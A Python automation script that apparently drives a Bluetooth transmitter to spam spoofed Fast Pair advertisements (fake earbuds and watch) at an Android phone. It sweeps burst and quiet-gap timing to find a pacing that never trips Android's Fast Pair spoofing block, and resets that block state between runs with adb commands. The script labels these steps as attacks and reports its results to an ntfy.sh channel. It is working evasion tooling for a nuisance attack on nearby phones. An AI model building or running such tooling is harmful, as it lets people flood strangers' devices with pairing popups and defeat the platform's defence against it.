#!/usr/bin/env python3
"""UNATTENDED clean-reputation equilibrium sweep: FIXED earbud cast (0x07) vs FIXED watch cast (0x0B).

Fixed small cast + duty-cycle pacing is the sustain winner (rotating variety trips the detector
fast). This sweeps the quiet-gap to find where the rate/reputation accumulator fully decays each
cycle -> no trip (indefinite). Each config starts from a CLEAN reputation (force-stop GMS clears
FastPairCache block state) + revives the scanner (BT toggle) and verifies a popup before measuring,
so no false-nulls and no inherited poisoning. Headline metric = time-to-first-block. ntfy throughout.
"""
import time, subprocess, serial, os, traceback

PORT = "COM22"
ADB = r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY = "ntfy.sh/gfhb-drones-48c5978f93e6d148"
LOG  = os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixed_sweep_results.log")

DWELL, IV = 4, 20
WINDOW, CONFIRM, WARMUP, RETRIES = 600, 900, 110, 2   # 10min configs, 15min confirm
BURST, CAST = 50, 3
# (attack, label, quiet) ladder. 0x07 = fixed earbuds, 0x0B = fixed watch. Sweep quiet upward.
LADDER = [
    (0x07, "earbud", 30), (0x07, "earbud", 60), (0x07, "earbud", 90),
    (0x0B, "watch",  30), (0x0B, "watch",  60), (0x0B, "watch",  90),
]

def ntfy(msg, title="SleazyCrow fixed", prio=None):
    try:
        a=["curl","-s","-m","15",NTFY,"-H",f"Title: {title}","-d",msg]
        if prio: a[5:5]=["-H",f"Priority: {prio}"]
        subprocess.run(a, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception: pass

def logline(s):
    print(s, flush=True)
    try:
        with open(LOG,"a",encoding="utf-8") as f: f.write(s+"\n")
    except Exception: pass

def sh(*a): subprocess.run([ADB,*a], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def frame(p):
    b=bytes([0xAA,0x01,0,0,1,len(p)&0xFF,(len(p)>>8)&0xFF])+p
    x=0
    for z in b: x^=z
    return b+bytes([x])

def clean_reset():
    """Clear the FastPairCache block reputation (force-stop GMS) and bring the scanner back."""
    sh("shell","am","force-stop","com.google.android.gms")
    sh("shell","svc","power","stayon","true")
    sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
    sh("shell","svc","bluetooth","disable"); time.sleep(3)
    sh("shell","svc","bluetooth","enable");  time.sleep(12)
    sh("logcat","-c"); time.sleep(10)

def stop_attack():
    try:
        s=serial.Serial(PORT,115200,timeout=0.2); time.sleep(3.5)
        s.write(frame(bytes([0x78]))); s.flush(); time.sleep(0.3); s.close()
    except Exception as e: logline(f"  (stop warn {e})")

def start_attack(attack, quiet):
    s=serial.Serial(PORT,115200,timeout=0.2); time.sleep(3.5); s.reset_input_buffer()
    s.write(frame(bytes([0x7A,IV,CAST,0,DWELL,45,BURST,quiet]))); s.flush(); time.sleep(0.3)
    s.write(frame(bytes([0x77,attack]))); s.flush(); time.sleep(0.4); s.close()

def run_cfg(attack, quiet, window):
    for attempt in range(RETRIES+1):
        clean_reset()
        start_attack(attack, quiet)
        sh("logcat","-c")
        nb=window//30+1; bpop=[0]*nb; bblk=[0]*nb; pops=blks=0; first_pop=first_blk=None
        p=subprocess.Popen([ADB,"logcat","-v","brief"], stdout=subprocess.PIPE, text=True, errors="replace")
        t0=time.time(); warm_ok=False
        try:
            while time.time()-t0 < window:
                line=p.stdout.readline()
                if not line:
                    if time.time()-t0>=window: break
                    continue
                low=line.lower()
                if "fastpair" not in low and "nearby" not in low and "halfsheet" not in low: continue
                el=time.time()-t0; b=int(el//30)
                if b>=nb: continue
                if "should trigger a half sheet" in low:
                    pops+=1; bpop[b]+=1
                    if first_pop is None: first_pop=el; warm_ok=True
                elif "spoofing" in low or "blocking" in low:
                    blks+=1; bblk[b]+=1
                    if first_blk is None: first_blk=el
                # abort a dead warmup early (no popup AND no block in WARMUP = scanner dead)
                if not warm_ok and el>WARMUP and first_blk is None:
                    break
        finally:
            p.terminate()
        stop_attack()
        if warm_ok or first_blk is not None:
            return dict(pops=pops,blks=blks,first_pop=first_pop,first_blk=first_blk,
                        bpop=bpop[:window//30],bblk=bblk[:window//30])
        logline(f"    warmup{attempt}: scanner dead (no popup/block in {WARMUP}s) -> retry")
    return None

def main():
    open(LOG,"a",encoding="utf-8").write(f"\n===== FIXED SWEEP {time.strftime('%Y-%m-%d %H:%M:%S')} =====\n")
    ntfy(f"FIXED sweep START: earbud(0x07) vs watch(0x0B), quiet 30/60/90, {WINDOW//60}min each, clean reputation per config.", prio="default")
    results=[]; ideal=None
    for i,(atk,lbl,quiet) in enumerate(LADDER):
        tag=f"{lbl}(0x{atk:02X}) burst{BURST}/quiet{quiet}/cast{CAST}"
        try:
            logline(f"\n[{i+1}/{len(LADDER)}] {tag}  {time.strftime('%H:%M:%S')}")
            r=run_cfg(atk,quiet,WINDOW)
            if r is None:
                logline(f"  {tag}: SCANNER DEAD - skipped"); ntfy(f"[{i+1}] {tag}: scanner dead"); continue
            verd="NO BLOCKS (candidate)" if r["blks"]==0 else f"trips {r['first_blk']:.0f}s"
            logline(f"  {tag}: pops={r['pops']} ({r['pops']*60.0/WINDOW:.1f}/min) blocks={r['blks']} first_pop={r['first_pop']} -> {verd}")
            logline(f"    pop/30s {r['bpop']}"); logline(f"    blk/30s {r['bblk']}")
            ntfy(f"[{i+1}/{len(LADDER)}] {tag}: {r['pops']} pops, {r['blks']} blk, {verd}")
            results.append((atk,lbl,quiet,r))
            if r["blks"]==0 and r["pops"]>3:
                logline(f"  -> CANDIDATE, confirm {CONFIRM//60}min..."); ntfy(f"Candidate {tag} clean {WINDOW//60}min - confirming {CONFIRM//60}min")
                rc=run_cfg(atk,quiet,CONFIRM)
                if rc and rc["blks"]==0 and rc["pops"]>3:
                    ideal=(atk,lbl,quiet,rc)
                    logline(f"\n*** IDEAL: {tag} {rc['pops']} pops 0 blocks over {CONFIRM//60}min ***")
                    ntfy(f"EQUILIBRIUM: {tag} ran {CONFIRM//60}min, {rc['pops']} pops, ZERO blocks!", title="SleazyCrow IDEAL", prio="high")
                    break
                else:
                    cv="dead" if rc is None else (f"tripped {rc['first_blk']:.0f}s" if rc['first_blk'] else "?")
                    logline(f"  confirm {tag}: {cv}"); ntfy(f"Confirm {tag}: {cv} - continuing")
        except Exception as e:
            logline(f"  !! {tag} error {e}\n{traceback.format_exc()}"); ntfy(f"{tag} ERROR {e}", prio="high")
            try: stop_attack()
            except Exception: pass
        if i<len(LADDER)-1 and ideal is None:
            logline("  ...cooldown 90s..."); time.sleep(90)

    logline("\n===== FIXED SWEEP SUMMARY =====")
    for atk,lbl,quiet,r in results:
        v="INDEFINITE" if r["blks"]==0 else f"trips {r['first_blk']:.0f}s"
        logline(f"  {lbl}(0x{atk:02X}) quiet{quiet}: {r['pops']:>3} pops {r['blks']:>4} blk -> {v}")
    if ideal:
        a,l,q,rc=ideal; msg=f"IDEAL = {l}(0x{a:02X}) quiet{q}s: {rc['pops']} pops, 0 blocks over {CONFIRM//60}min. Equilibrium!"
    elif results:
        best=max(results,key=lambda t:(t[3]['first_blk'] or 1e9)); a,l,q,r=best
        msg=f"No full equilibrium. Longest = {l}(0x{a:02X}) quiet{q}s (first block {r['first_blk']:.0f}s). Per-phone ceiling."
    else:
        msg="FIXED sweep: no valid results."
    logline("\n"+msg); ntfy(msg, title="SleazyCrow FIXED DONE", prio="high")

if __name__=="__main__":
    try: main()
    except Exception as e:
        logline(f"FATAL {e}\n{traceback.format_exc()}"); ntfy(f"FIXED sweep FATAL {e}", prio="high")
